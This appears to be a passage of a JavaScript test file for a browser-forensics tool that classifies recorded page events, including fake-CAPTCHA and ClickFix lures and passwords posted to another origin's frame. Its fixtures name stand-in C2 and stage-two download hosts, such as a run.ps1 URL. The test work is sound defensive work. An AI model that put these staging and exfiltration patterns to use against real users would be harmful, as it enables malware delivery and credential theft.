  const after = run([left].concat(Array.from({ length: 171 }, (_, n) => req(n, 56135 + n * 23, '/err.cgi'))));
  assert.ok(!after.some((x) => x.id === 'session-polling'), 'requests after the page was left at Finish are not polling: ' + JSON.stringify(after.map((x) => [x.id, x.title])));
  const a = after.find((x) => x.id === 'requests-after-page-left'); assert.ok(a && a.weight === 'info' && a.title === '171 requests to /err.cgi on shop.example, sent after the recorder left the page at Finish', JSON.stringify(after.map((x) => [x.id, x.weight, x.title])));
  // polling before the leave is told as before, without the requests after it
  const both = run([left].concat(Array.from({ length: 30 }, (_, n) => req(n, 10000 + n * 1000, '/api/state')), Array.from({ length: 5 }, (_, n) => req(100 + n, 50000 + n * 300, '/api/state'))));
  const p2 = both.find((x) => x.id === 'session-polling'); assert.ok(p2 && p2.title === 'Page polled /api/state on shop.example 30 times' && /5 more after the recorder left the page at Finish/.test(p2.detail), JSON.stringify(both.map((x) => [x.id, x.title, x.detail])));
}
console.log('case-model requests after the page was left at Finish are not polling ok');
// CAPTCHA wording read in a CAPTCHA provider’s own check frame (DataDome’s geo.captcha-delivery.com, saved before the recorder
// left those frames out) is not a lure: no fake-CAPTCHA line, and above all no line saying "That host is not a CAPTCHA provider". Wording in a
// frame from any other host is told as before.
{ const t0 = Date.UTC(2026, 11, 12, 10, 40, 0); const lure = (n, frameUrl) => ({ event_id: 'CF' + n, type: 'lure-text-detected', timestamp_utc: new Date(t0 + 1000 * n).toISOString(), tab_id: 'TAB-1', page_url: 'https://www.shop.example/', frame: 'subframe', frame_url: frameUrl, families: ['fake-captcha'], matches: [{ family: 'fake-captcha', text: 'Verify you are human' }], text_length: 400 });
  const run = (list) => { const evs = [{ event_id: 'CF-0', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }].concat(list); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'CF' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)).filter((o) => o.id === 'fake-captcha-lure'); };
  const dd = run([lure(1, 'https://geo.captcha-delivery.com/captcha/?initialCid=x')]); assert.equal(dd.length, 0, JSON.stringify(dd.map((o) => [o.title, o.detail])));
  const other = run([lure(1, 'https://check.other-host.example/v')]); assert.ok(other.length === 1 && /That host is not a CAPTCHA provider/.test(other[0].detail), JSON.stringify(other.map((o) => o.title))); }
console.log('case-model CAPTCHA wording in a provider check frame is not a lure ok');
// Polling is asking an address again and again over time. A shop's page (12 Dec 2026) sent 40 tracking POSTs to one address in
// clusters, 24 of them within half a second across a second boundary, and the case read "notable: Page polled ... 40 times" (the burst rule
// looked at quarter-second buckets only). When half of the requests or more left within any one second, it is a burst, listed as
// information; a page that asks every 300 ms, or one that asks twenty times a second for a while, is still polling.
{ const t0 = Date.UTC(2026, 11, 12, 12, 4, 0); const req = (n, ms) => ({ event_id: 'PB' + n, type: 'network-request', timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: 'https://shop.example/', source_id: 'cdp.network', request_id: 'PB' + n, url: 'https://shop.example/gate/webapi/v3/pis/1990bdf4', method: 'POST', resource_type: 'Fetch' });
  const run = (times) => { const evs = [{ event_id: 'PB-0', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }].concat(times.map((ms, n) => req(n, ms))).sort((a, b) => Date.parse(a.timestamp_utc) - Date.parse(b.timestamp_utc)); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'PB' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const clusters = [25600, 25610, 25620, 26100].concat(Array.from({ length: 24 }, (_, n) => 27550 + n * 20), [31300, 31350, 31400, 31410, 31420, 31900, 31910, 33900, 36300, 37300, 37310, 37400]);
  const a = run(clusters); assert.ok(!a.some((x) => x.id === 'session-polling'), 'clusters are not polling: ' + JSON.stringify(a.map((x) => [x.id, x.title])));
  const b = a.find((x) => x.id === 'requests-in-one-burst'); assert.ok(b && b.weight === 'info' && /40 requests to \/gate\/webapi\/v3\/pis\/1990bdf4 on shop\.example, 24 of them within one second/.test(b.title), JSON.stringify(b));
  assert.ok(run(Array.from({ length: 40 }, (_, n) => 1000 + n * 300)).some((x) => x.id === 'session-polling'), 'a page that asks every 300 ms is polling');
  assert.ok(run(Array.from({ length: 200 }, (_, n) => 1000 + n * 50)).some((x) => x.id === 'session-polling'), 'a page that asks twenty times a second for ten seconds is polling'); }
console.log('case-model requests in clusters within one second are not polling ok');
// A token a bot check's own frame keeps in its own storage is the check's, not the site's. On three Czech shops (12 Dec 2026)
// Cloudflare's challenge frame (challenges.cloudflare.com) wrote cf.turnstile.u to localStorage and each case read "notable: 1 credential-like
// value(s) persisted in browser storage", naming neither the frame nor the check. Such writes are listed as information that names the
// check (as its probes and messages are listed); what the site itself stores is told as before.
{ const t0 = Date.UTC(2026, 11, 12, 15, 10, 0); let seq = 0; const w = (origin, frame, key) => ({ event_id: 'TS' + (++seq), type: 'main-world-hook-event', timestamp_utc: new Date(t0 + seq * 1000).toISOString(), tab_id: 'TAB-1', page_url: 'https://www.shop.example/', origin, frame, hook_event_name: 'storage-write', hook_data: { capability: 'storage', store: 'localStorage', action: 'set', key, value_length: 106, value_hash: '77422f03443e77a1', classification: 'opaque-token', count: 1 }, capability: 'storage' });
  const run = (list) => { const evs = [{ event_id: 'TS-0', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }].concat(list); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'TS' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const a = run([w('https://challenges.cloudflare.com', 'subframe', 'cf.turnstile.u')]); assert.ok(!a.some((o) => o.id === 'token-persisted'), 'a check frame\u2019s own token is not the site\u2019s: ' + JSON.stringify(a.map((o) => [o.id, o.weight, o.title])));
  const ci = a.find((o) => o.id === 'check-frame-token-persisted'); assert.ok(ci && ci.weight === 'info' && ci.title === 'Credential-like value kept in its own storage by Cloudflare\u2019s check frame (challenges.cloudflare.com)' && /cf\.turnstile\.u/.test(ci.detail), JSON.stringify(ci));
  const b = run([w('https://challenges.cloudflare.com', 'subframe', 'cf.turnstile.u'), w('https://www.shop.example', 'main', 'auth_token')]); const bn = b.find((o) => o.id === 'token-persisted'); assert.ok(bn && bn.weight === 'notable' && /^1 credential-like/.test(bn.title) && /auth_token/.test(bn.detail) && !/cf\.turnstile/.test(bn.detail), JSON.stringify(bn)); }
console.log('case-model a check frame\u2019s own stored token is not the site\u2019s ok');
// Cloudflare's challenge page in another language. laredoute.fr (12 Dec 2026) answered the document with HTTP 403 from a
// server naming itself cloudflare, with cf-ray and cf-mitigated: challenge, titled "Just a moment...", and its French text ("Merci de
// confirmer que vous n'êtes pas un robot") read as CAPTCHA wording; the case said "notable: CAPTCHA wording in the page's own document"
// ("not inside a frame from a CAPTCHA provider") and never said the visit ended on Cloudflare's challenge. Where the site's last
// document on the tab is Cloudflare's own challenge, that page's own CAPTCHA wording is Cloudflare's and the visit is told as ending on
// the challenge, whatever the language; the same wording on a page the site served itself is told as before.
{ const t0 = Date.UTC(2026, 11, 12, 16, 16, 47); let seq = 0; const ev = (type, extra, ms) => Object.assign({ event_id: 'CF' + (++seq), type, timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: 'https://www.shop.example/' }, extra);
  const run = (headers, status) => { const evs = [{ event_id: 'CF-0', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, ev('network-request', { request_id: 'D1', url: 'https://www.shop.example/', resource_type: 'Document', method: 'GET' }, 100), ev('network-response', { request_id: 'D1', url: 'https://www.shop.example/', status, response_headers: headers }, 300), ev('did-navigate', { url: 'https://www.shop.example/', http_response_code: status }, 320), ev('network-request', { request_id: 'C1', url: 'https://challenges.cloudflare.com/cdn-cgi/challenge-platform/h/b/turnstile/f/av0/rch/gpa42', resource_type: 'Document', method: 'GET' }, 900), ev('lure-text-detected', { frame: 'top', families: ['fake-captcha'], matches: [{ family: 'fake-captcha', text: 'Merci de confirmer que vous n\u2019\u00eates pas un robot' }], text_length: 155 }, 2000)];
    evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'CF' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const a = run({ Server: 'cloudflare', 'CF-RAY': 'a68e09666db923c3-CDG', 'cf-mitigated': 'challenge' }, 403); assert.ok(!a.some((o) => o.id === 'fake-captcha-lure'), 'Cloudflare\u2019s own challenge page is not a fake CAPTCHA: ' + JSON.stringify(a.map((o) => [o.id, o.weight, o.title])));
  assert.ok(a.some((o) => o.id === 'cloudflare-challenge-not-passed' && o.title === 'The visit to www.shop.example ended on Cloudflare\u2019s challenge') && !a.some((o) => o.id === 'site-answered-with-error'), JSON.stringify(a.map((o) => [o.id, o.title])));
  const b = run({ Server: 'nginx' }, 200); assert.ok(b.some((o) => o.id === 'fake-captcha-lure' && o.weight === 'notable'), 'the same wording on a page the site served is told: ' + JSON.stringify(b.map((o) => [o.id, o.weight]))); }
console.log('case-model Cloudflare\u2019s challenge page in another language is the challenge ok');
// From a reviewing analyst's points on a ClickFix kit on a clinic's site (12 Dec 2026). (1) The kit reported each step of the lure
// to its own host at one address, with the step in a parameter (event=os, view, copy, check_execute) beside the site's name and one id;
// the step was read only from the last part of the path, so nothing was said. (2) The first clipboard write came 14 ms after the
// analyst pressed the drawn check (a pointerdown), before that press was journaled as a click, and nothing said so: a reader saw the page
// write first. Now the steps are read from a parameter whose values change, and the clipboard finding names the press it followed.
{ const t0 = Date.UTC(2026, 11, 12, 17, 38, 16); let n = 0; const ev = (ms, type, extra) => Object.assign({ event_id: 'SR' + (++n), type, timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: 'https://clinic.example.org/' }, extra);
  const trk = (ms, step) => ev(ms, 'network-request', { request_id: 'T' + ms, method: 'GET', resource_type: 'Fetch', url: 'https://c2.example.net/8pchkbdes5/api?t=387ac9043e4e3da264c7bde7ea7ac373d926e24b&track=1&event=' + step + '&domain=clinic.example.org' });
  const evs = [{ event_id: 'SR0', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, ev(100, 'did-navigate', { url: 'https://clinic.example.org/', http_response_code: 200 }), trk(6900, 'os'), trk(6910, 'view'),
    ev(24727, 'pointerdown', { is_trusted: true, button: 0, target: { tag: 'DIV', selector: 'div#cf-ts-check', text: '' } }), ev(24741, 'clipboard-write-attempt', { operation: 'write', phase: 'attempt', method: 'navigator.clipboard.writeText', classification: 'powershell-like', risk: 'high', signals: ['shell', 'fetch', 'run-step'], content_length: 69, content_hash: 'ab'.repeat(32), plaintext_retained: false }),
    ev(24790, 'click', { is_trusted: true, button: 0, target: { tag: 'DIV', selector: 'div#cf-ts', text: 'Verify you are human' } }), trk(25100, 'copy'), trk(25800, 'check_execute'), trk(30400, 'check_execute')];
  evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'SR' }, events: evs, artifacts: [] }); const es = mm.events || evs; const obs = model.deriveObservations(mm, es, model.extractIndicators(mm, es));
  const st = obs.find((o) => o.id === 'visit-steps-reported'); assert.ok(st && st.weight === 'notable' && /reported the visit to c2\.example\.net step by step \(os, view, copy, check_execute\)/.test(st.title) && /event=/.test(st.detail) && /after the page wrote to the clipboard/.test(st.detail), 'steps read from a parameter: ' + JSON.stringify(st));
  const cb = obs.find((o) => o.id === 'clipboard-command-like'); assert.ok(cb && /The first write came 14 ms after the analyst pressed div#cf-ts-check/.test(cb.detail) && cb.press_ms === t0 + 24727, 'the press before the write: ' + JSON.stringify(cb && { detail: cb.detail, press_ms: cb.press_ms }));
  const one = [{ event_id: 'SR0', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, ev(100, 'did-navigate', { url: 'https://clinic.example.org/', http_response_code: 200 }), trk(6900, 'view'), trk(7900, 'view'), trk(8900, 'view')]; one.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); });
  const m1 = model.buildCaseModel({ manifest: { case_id: 'SR1' }, events: one, artifacts: [] }); const e1 = m1.events || one; assert.ok(!model.deriveObservations(m1, e1, model.extractIndicators(m1, e1)).some((o) => o.id === 'visit-steps-reported'), 'one repeated value is not steps'); }
console.log('case-model a lure reporting its steps in a parameter, and the press before a clipboard write ok');
// The command a ClickFix kit staged named verification-code.com/8pchkbdes5/..., and the same page had loaded its lure and
// reported its steps at interseq.at/8pchkbdes5/api: one id in both paths ties the next-stage host to the host that served the lure, and a
// reviewing analyst found it only by reading the addresses. The staged-command finding now says so. A common path part (api, static) is not an id.
{ const t0 = Date.UTC(2026, 11, 12, 17, 38, 16); let n = 0; const ev = (ms, type, extra) => Object.assign({ event_id: 'CI' + (++n), type, timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: 'https://clinic.example.org/' }, extra);
  const run = (urls) => { const evs = [{ event_id: 'CI0', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, ev(100, 'did-navigate', { url: 'https://clinic.example.org/', http_response_code: 200 }),
      ev(2100, 'network-request', { request_id: 'A1', method: 'GET', resource_type: 'Script', url: 'https://c2.example.net/8pchkbdes5/api?_v=29951618' }), ev(6900, 'network-request', { request_id: 'A2', method: 'GET', resource_type: 'Image', url: 'https://c2.example.net/8pchkbdes5/api?event=os' }),
      ev(7000, 'network-request', { request_id: 'A3', method: 'GET', resource_type: 'Script', url: 'https://cdn.example.com/static/api/app.js' }),
      ev(24741, 'clipboard-write-attempt', { operation: 'write', phase: 'attempt', classification: 'powershell-like', risk: 'high', signals: ['shell', 'fetch'], content_length: 69, content_hash: 'ab'.repeat(32), plaintext_retained: false, stage2_urls: urls })];
    evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'CI' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)).find((o) => o.id === 'stage2-url-in-command'); };
  const a = run(['https://verification-code.com/8pchkbdes5/3c1c9bdc0feeb419']); assert.ok(a && /shares the part 8pchkbdes5 with 2 requests the page made to c2\.example\.net/.test(a.detail), 'the shared id: ' + JSON.stringify(a && a.detail));
  const b = run(['https://next.example.org/static/api/run.ps1']); assert.ok(b && !/shares the part/.test(b.detail), 'common path parts are not ids: ' + JSON.stringify(b && b.detail)); }
console.log('case-model a staged command sharing an id with the lure host ok');
// A message between a page and another origin's frame was notable whenever it held a web address or was over 2,000 characters.
// In 435 saved real-site cases with messages, 105 had such a line, nearly all a site talking to its own widget (btod.com telling its
// Trustpilot frame {"command":"setId","url":...}). An address or a size says nothing about what crossed: those messages are now listed as
// information. A token, an e-mail address or a credential word in the message keeps it notable, also when the page hook named only the
// address (it names the first kind it finds); an address that itself holds a long hex id is not a token.
{ const t0 = Date.UTC(2026, 11, 12, 20, 31, 38); let n = 0; const msg = (ms, d) => ({ event_id: 'WM' + (++n), type: 'main-world-hook-event', timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: 'https://www.shop.example/', origin: 'https://widget.reviews.example', frame: 'subframe', hook_event_name: 'cross-context-message', capability: 'messaging', source: 'main-world-hook', hook_data: Object.assign({ capability: 'messaging', via: 'window.postMessage', direction: 'received', origin: 'https://www.shop.example', source_relation: 'parent', data_type: 'object', ports: 0, classification: 'contains-url', cross_origin: true, count: 1, bytes: 80, sample: '{"command":"setId","widgetId":1,"url":"https://www.shop.example/chairs"}' }, d || {}) });
  const run = (list) => { const evs = [{ event_id: 'WM0', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }].concat(list); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'WM' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)).filter((o) => /^cross-context-message/.test(o.id)); };
  const a = run([msg(1000), msg(1100), msg(1200, { classification: 'large-blob', bytes: 4200, sample: '{"config":"' + 'x'.repeat(200) + '"}' })]); assert.ok(a.length === 1 && a[0].id === 'cross-context-message' && a[0].weight === 'info', 'an address or a size alone is information: ' + JSON.stringify(a.map((x) => [x.id, x.weight])));
  assert.equal(a[0].title, 'postMessage received from parent https://www.shop.example \u00b7 3 message(s)'); assert.match(a[0].detail, /Content classified as contains-url, large-blob\./);
  const hex = run([msg(1000, { sample: '{"frame":"https://63291f085dcfa10244c140cd6bf22900.safeframe.ads.example/x.html"}' })]); assert.ok(hex[0] && hex[0].weight === 'info', 'a hex id inside an address is not a token: ' + JSON.stringify(hex.map((x) => [x.id, x.weight])));
  const word = run([msg(1000, { sample: '{"url":"https://www.shop.example/login","field":"password"}' })]); assert.ok(word[0] && word[0].id === 'cross-context-message-sensitive' && word[0].weight === 'notable', 'a credential word the hook did not name: ' + JSON.stringify(word.map((x) => [x.id, x.weight])));
  assert.match(word[0].detail, /Content classified as contains-url, credential-wordlist\./);
  const tok = run([msg(1000, { classification: 'opaque-token', sample: 'QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVphYmNkZWZnaGlqa2xtbm9w' })]); assert.ok(tok[0] && tok[0].weight === 'notable', 'a token stays notable'); }
console.log('case-model a message that holds only an address ok');
// Typed text a page passed to a frame of another origin in a message (found in memory by the recorder) is told as a message
// posted to that frame, not as a request sent to a host: nothing went over the network in it.
{ const t0 = Date.UTC(2026, 11, 12, 22, 16, 55); let n = 0; const ev = (ms, type, extra) => Object.assign({ event_id: 'PT' + (++n), type, timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: 'https://shop.example/' }, extra);
  const evs = [{ event_id: 'PT0', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, ev(100, 'did-navigate', { url: 'https://shop.example/', http_response_code: 200 }),
    ev(2000, 'input', { field: { name: 'password', type: 'password', value_length: 9, sensitive: true } }),
    ev(2100, 'main-world-hook-event', { hook_event_name: 'cross-context-message', origin: 'https://collector.example', frame: 'subframe', hook_data: { via: 'window.postMessage', direction: 'received', origin: 'https://shop.example', source_relation: 'parent', cross_origin: true, count: 1, classification: 'plain', sample: '{"t":"v"}' } }),
    ev(2400, 'typed-secret-sent', { ref_event_id: 'PT4', field_label: 'Password', value_length: 9, whole_value: true, matched_chars: 9, encoding: 'as written', where: 'in a message posted from https://shop.example to a frame of https://collector.example', host: 'collector.example', url: 'https://collector.example/', before_submit: true, message_kept: false, posted_from: 'https://shop.example', posted_to: 'https://collector.example' })];
  evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'PT' }, events: evs, artifacts: [] }); const es = mm.events || evs; const o = model.deriveObservations(mm, es, model.extractIndicators(mm, es));
  const f = o.find((x) => /^typed-secret-sent/.test(x.id)); assert.ok(f && f.weight === 'high' && f.title === 'Text typed into "Password" was sent to a frame of https://collector.example before the form was submitted', JSON.stringify(o.map((x) => [x.id, x.weight, x.title])));
  assert.match(f.detail, /1 of 1 message\(s\) posted to that frame carried the whole text, as written, in a message posted from https:\/\/shop\.example to a frame of https:\/\/collector\.example/); assert.match(f.detail, /a message is passed inside the browser/); }
console.log('case-model typed text posted to another origin\u2019s frame ok');
// The page's HTML posted to a frame of another origin (recognised in memory from the message) is told as page content sent to
// that frame in a posted message, with the sender named in the detail.
{ const t0 = Date.UTC(2026, 11, 13, 4, 0, 0); const evs = [{ event_id: 'PH0', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, { event_id: 'PH1', type: 'did-navigate', timestamp_utc: new Date(t0 + 100).toISOString(), tab_id: 'TAB-1', url: 'https://shop.example/', http_response_code: 200 },
    { event_id: 'PH2', type: 'page-content-sent-over-channel', timestamp_utc: new Date(t0 + 1200).toISOString(), tab_id: 'TAB-1', channel: 'post-message', channel_label: 'https://shop.example>https://collector.example', content_kind: 'html', message_bytes: 1180, read_chars: 1180, url: 'https://collector.example/', host: 'collector.example', posted_from: 'https://shop.example', posted_to: 'https://collector.example', occurrence: 1, message_kept: false }];
  evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'PH' }, events: evs, artifacts: [] }); const es = mm.events || evs; const o = model.deriveObservations(mm, es, model.extractIndicators(mm, es));
  const f = o.find((x) => x.id === 'page-content-sent'); assert.ok(f && f.weight === 'notable' && f.title === 'Page HTML sent to a frame of https://collector.example in a posted message', JSON.stringify(o.map((x) => [x.id, x.weight, x.title])));
  assert.match(f.detail, /^1 posted message \(recognised from the first 1180 characters of what that frame received from https:\/\/shop\.example; a message is passed inside the browser and is not in the case\)/); }
console.log('case-model page content posted to another origin\u2019s frame ok');
// The same content sent through a MessageChannel port that came with a message from another origin is named as such.
{ const t0 = Date.UTC(2026, 11, 13, 6, 0, 0); const evs = [{ event_id: 'PP0', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, { event_id: 'PP1', type: 'did-navigate', timestamp_utc: new Date(t0 + 100).toISOString(), tab_id: 'TAB-1', url: 'https://shop.example/', http_response_code: 200 },
    { event_id: 'PP2', type: 'page-content-sent-over-channel', timestamp_utc: new Date(t0 + 1200).toISOString(), tab_id: 'TAB-1', channel: 'message-port', channel_label: 'https://shop.example>https://collector.example', content_kind: 'dom-tree', message_bytes: 4000, read_chars: 4000, url: 'https://collector.example/', host: 'collector.example', posted_from: 'https://shop.example', posted_to: 'https://collector.example', occurrence: 1, message_kept: false }];
  evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'PP' }, events: evs, artifacts: [] }); const es = mm.events || evs; const o = model.deriveObservations(mm, es, model.extractIndicators(mm, es));
  const f = o.find((x) => x.id === 'page-content-sent'); assert.ok(f && f.weight === 'notable' && f.title === 'A serialized page tree (DOM) sent to a frame of https://collector.example in a MessageChannel message', JSON.stringify(o.map((x) => [x.id, x.weight, x.title]))); }
console.log('case-model page content sent through a MessageChannel port ok');
// VWO Insights' recording uploads (dc-us01.wingify.net on vwo.com) and Lucky Orange's live socket (in.visitors.live) name the service; VWO's testing script alone does not.
{ const t0 = Date.UTC(2026, 11, 13, 6, 14, 0); let n = 0; const run = (urls) => { const evs = [{ event_id: 'VW0', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }].concat(urls.map((u, k) => ({ event_id: 'VW' + (++n), type: 'network-request', timestamp_utc: new Date(t0 + 1000 + k).toISOString(), tab_id: 'TAB-1', page_url: 'https://shop.example/', request_id: 'V' + k, method: 'POST', url: u }))); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'VW' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)).filter((o) => o.id === 'session-recording-service').map((o) => o.title); };
  assert.deepEqual(run(['https://dc-us01.wingify.net/upload']), ['Session-recording service on the page: VWO Insights']); assert.deepEqual(run(['wss://in.visitors.live/socket']).length, 1);
  assert.deepEqual(run(['https://dev.visualwebsiteoptimizer.com/j.php?a=1', 'https://collect.wingify.net/events']), [], 'VWO testing alone is not named'); }
console.log('case-model VWO Insights and Lucky Orange socket named ok');
// Medallia DXA (Decibel Insight) on jbhifi.com.au: the typed search went to collection.decibelinsight.net and the case did not
// say that host belongs to a session-recording service. Medallia’s feedback hosts (medallia.com.au, kampyle) are not named.
{ const t0 = Date.UTC(2026, 11, 13, 6, 14, 0); let n = 0; const run = (urls) => { const evs = [{ event_id: 'VW0', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }].concat(urls.map((u, k) => ({ event_id: 'VW' + (++n), type: 'network-request', timestamp_utc: new Date(t0 + 1000 + k).toISOString(), tab_id: 'TAB-1', page_url: 'https://shop.example/', request_id: 'V' + k, method: 'POST', url: u }))); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'MD' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)).filter((o) => o.id === 'session-recording-service').map((o) => o.title); }; assert.deepEqual(run(['https://collection.decibelinsight.net/i/14202/da/']), ['Session-recording service on the page: Medallia DXA (Decibel Insight)']); assert.deepEqual(run(['https://analytics-fe.digital-cloud-syd1.medallia.com.au/api/web/events']), []); }
console.log('case-model Medallia DXA named ok');
// Zoho PageSense records sessions (a 476 KB “srrd” upload to pagesense-collect.zoho.in, flagged by its format); the service was not
// named. Only PageSense’s own hosts are: zoho.in serves many other Zoho products.
{ const t0 = Date.UTC(2026, 11, 13, 6, 14, 0); let n = 0; const run = (urls) => { const evs = [{ event_id: 'VW0', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }].concat(urls.map((u, k) => ({ event_id: 'VW' + (++n), type: 'network-request', timestamp_utc: new Date(t0 + 1000 + k).toISOString(), tab_id: 'TAB-1', page_url: 'https://shop.example/', request_id: 'V' + k, method: 'POST', url: u }))); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'PS' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)).filter((o) => o.id === 'session-recording-service').map((o) => o.title); }; assert.deepEqual(run(['https://pagesense-collect.zoho.in/psimg.gif?type=7']), ['Session-recording service on the page: Zoho PageSense']); assert.deepEqual(run(['https://cdn-in.pagesense.io/js/a/b.js']).length, 1); assert.deepEqual(run(['https://salesiq.zoho.in/visitor/v2/channels/website']), [], 'other Zoho services are not named'); }
console.log('case-model Zoho PageSense named ok');
// A page asked for files inside
// browser extensions (chrome-extension://<id>/...), which never go to the network and tell a page whether an extension is installed, and the
// case said nothing of it. It is now a finding that names the extensions, the paths, the scripts that asked and how the requests ended.
{ const t0 = Date.UTC(2026, 11, 14, 2, 0, 0); let n = 0; const ev = (ms, type, extra) => ({ event_id: 'X' + (++n), type, timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: 'https://shop.example/', ...extra });
  const probe = (ms, id, pth, caller) => [ev(ms, 'network-request', { url: 'chrome-extension://' + id + pth, method: 'GET', resource_type: 'Script', request_id: 'E' + ms, initiator: { type: 'script', stack: { callFrames: [{ functionName: 'probe', lineNumber: 0, columnNumber: 1, url: caller }] } } }), ev(ms + 1, 'network-failed', { request_id: 'E' + ms, url: 'chrome-extension://' + id + pth, error_text: 'net::ERR_FAILED' })];
  const list = [ev(0, 'session-start', {})].concat(probe(1000, 'nkbihfbeogaeaoehlefnkodbefgpgknn', '/manifest.json', 'https://js-cdn.example/embed.js?v=2'), probe(1010, 'bfnaelmomeimhlpmgjnjophhpkkoljpa', '/manifest.json', 'https://js-cdn.example/embed.js?v=2'), probe(1020, 'nkbihfbeogaeaoehlefnkodbefgpgknn', '/images/icon.png', 'https://js-cdn.example/embed.js'));
  list.forEach((e, i) => { e.event_sequence = i; }); const mm = model.buildCaseModel({ manifest: { case_id: 'XP' }, events: list, artifacts: [] }); const es = mm.events || list; const o = model.deriveObservations(mm, es, model.extractIndicators(mm, es)).find((x) => x.id === 'extension-probes');
  assert.ok(o && o.weight === 'notable' && o.title === 'The page asked for files of 2 browser extensions (3 requests)', JSON.stringify(o && [o.weight, o.title]));
  assert.ok(/nkbihfbeogaeaoehlefnkodbefgpgknn \(\/manifest\.json, \/images\/icon\.png\)/.test(o.detail) && /https:\/\/js-cdn\.example\/embed\.js \(3\)/.test(o.detail) && /All 3 failed \(net::ERR_FAILED\)/.test(o.detail), o.detail);
  assert.ok(!model.extractIndicators(mm, es).hosts.some((h) => /nkbih/.test(h.host)), 'still not a host contacted'); }
console.log('case-model extension probes are a finding ok');
// 266 GraphQL requests over 5 s read "notable: Page polled /api/2025-01/graphql.json ... 266 times"; they asked
// for 143 different things (product badges, contributor data, handles). Polling asks the same thing again and again: requests are compared
// with every token that holds a digit set aside (a timestamp, counter, UUID or random id does not make them differ), and when a third or
// more (and ten or more) differ, it is a page fetching different things through one address, an information line that says so.
{ const t0 = Date.UTC(2026, 11, 13, 12, 19, 0); let n = 0; const ev = (ms, extra) => ({ event_id: 'PL' + (++n), type: 'network-request', timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: 'https://books.example/', request_id: 'R' + n, ...extra });
  const obs = (list) => { const evs = [{ event_id: 'PL0', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }].concat(list); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'PL' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const words = ['harbour', 'meadow', 'lantern', 'cobalt', 'thistle', 'quarry', 'ember', 'willow', 'saffron', 'granite', 'orchid', 'falcon']; const handle = (k) => words[k % 12] + '-' + words[Math.floor(k / 12) % 12];
